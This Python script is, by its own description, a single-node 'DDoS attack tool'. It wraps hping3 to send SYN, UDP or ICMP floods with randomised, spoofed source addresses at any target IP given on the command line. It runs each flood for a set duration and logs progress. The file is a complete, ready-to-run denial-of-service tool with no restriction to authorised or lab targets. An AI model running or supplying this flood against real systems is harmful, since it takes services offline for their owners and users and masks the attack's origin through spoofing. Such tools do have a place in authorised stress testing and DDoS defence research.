#!/usr/bin/env python3
"""
hping3 Attack Script - Single Node Execution
Compatible with Python 3.5+
"""

import subprocess
import time
import signal
import os
import sys
import argparse
import logging
from datetime import datetime

class Hping3SingleAttack:
    """Execute hping3 attack from a single node"""
    
    def __init__(self, target_ip, target_port, duration, attack_type):
        self.target_ip = target_ip
        self.target_port = target_port
        self.duration = int(duration)
        self.attack_type = attack_type
        self.process = None
        # 兼容 Python 3.5：不用 f-string
        self.log_file = "/tmp/hping3_{}_{}.log".format(
            attack_type, 
            datetime.now().strftime('%Y%m%d_%H%M%S')
        )
        
        # Setup logging
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(message)s',
            handlers=[
                logging.FileHandler(self.log_file),
                logging.StreamHandler(sys.stdout)
            ]
        )
    
    def get_hping3_command(self):
        commands = {
            'syn': [
                'hping3',  # 不需要 sudo
                '-c', '10000',
                '-d', '120',
                '-S',
                '-w', '64',
                '-p', str(self.target_port),
                '--flood',
                '--rand-source',
                self.target_ip
                ],
            'udp': [
                'hping3',
                '-c', '100000',
                '-d', '120',
                '-w', '64',
                '-p', '81',
                '--udp',
                '--flood',
                '--rand-source',
                self.target_ip
                ],
            'icmp': [
                'hping3', '-q', '-n',
                '--rand-source',
                '--id', '0',
                '--icmp',
                '-d', '56',
                '--flood',
                self.target_ip
                ]
            }
        return commands.get(self.attack_type)
    
    def get_target_display(self):
        """Get target display string based on attack type"""
        if self.attack_type == 'icmp':
            return "{} (random source IP each packet)".format(self.target_ip)
        elif self.attack_type == 'udp':
            return "{}:81 (UDP, random source IP)".format(self.target_ip)
        else:  # syn
            return "{}:{} (random source IP)".format(self.target_ip, self.target_port)
    
    def start(self):
        """Start the attack"""
        cmd = self.get_hping3_command()
        
        if not cmd:
            logging.error("Unknown attack type: {}".format(self.attack_type))
            return False
        
        target_display = self.get_target_display()
        
        logging.info("=" * 50)
        logging.info("Starting {} FLOOD Attack".format(self.attack_type.upper()))
        logging.info("Target: {}".format(target_display))
        logging.info("Duration: {} seconds".format(self.duration))
        logging.info("Command: {}".format(' '.join(cmd)))
        logging.info("=" * 50)
        
        try:
            # Start hping3 process in a new process group
            self.process = subprocess.Popen(
                cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                preexec_fn=os.setsid
            )
            
            logging.info("Attack process started with PID: {}".format(self.process.pid))
            
            # Run for specified duration
            for i in range(self.duration):
                if i % 10 == 0 and i > 0:
                    logging.info("Attack running... {}/{} seconds".format(i, self.duration))
                time.sleep(1)
            
            # Stop the attack
            os.killpg(os.getpgid(self.process.pid), signal.SIGTERM)
            time.sleep(1)
            
            # Force kill if still running
            if self.process.poll() is None:
                os.killpg(os.getpgid(self.process.pid), signal.SIGKILL)
            
            logging.info("✅ {} flood attack completed successfully".format(self.attack_type.upper()))
            logging.info("Log saved to: {}".format(self.log_file))
            return True
            
        except Exception as e:
            logging.error("Attack failed: {}".format(e))
            return False

def main():
    parser = argparse.ArgumentParser(
        description='Single node hping3 DDoS attack tool'
    )
    
    parser.add_argument('--target-ip', required=True, help='Target IP address')
    parser.add_argument('--target-port', required=True, help='Target port - used for SYN attack')
    parser.add_argument('--duration', required=True, help='Attack duration in seconds')
    parser.add_argument('--attack-type', required=True, 
                       choices=['syn', 'udp', 'icmp'],
                       help='Type of attack: syn, udp, or icmp')
    
    args = parser.parse_args()
    
    # Validate port range only for SYN attack
    if args.attack_type == 'syn':
        try:
            port = int(args.target_port)
            if port < 1 or port > 65535:
                print("❌ Invalid port: {}. Must be between 1-65535".format(port))
                sys.exit(1)
        except ValueError:
            print("❌ Invalid port number: {}".format(args.target_port))
            sys.exit(1)
    
    # Execute attack
    attacker = Hping3SingleAttack(
        target_ip=args.target_ip,
        target_port=args.target_port,
        duration=args.duration,
        attack_type=args.attack_type
    )
    
    success = attacker.start()
    sys.exit(0 if success else 1)

if __name__ == "__main__":
    main()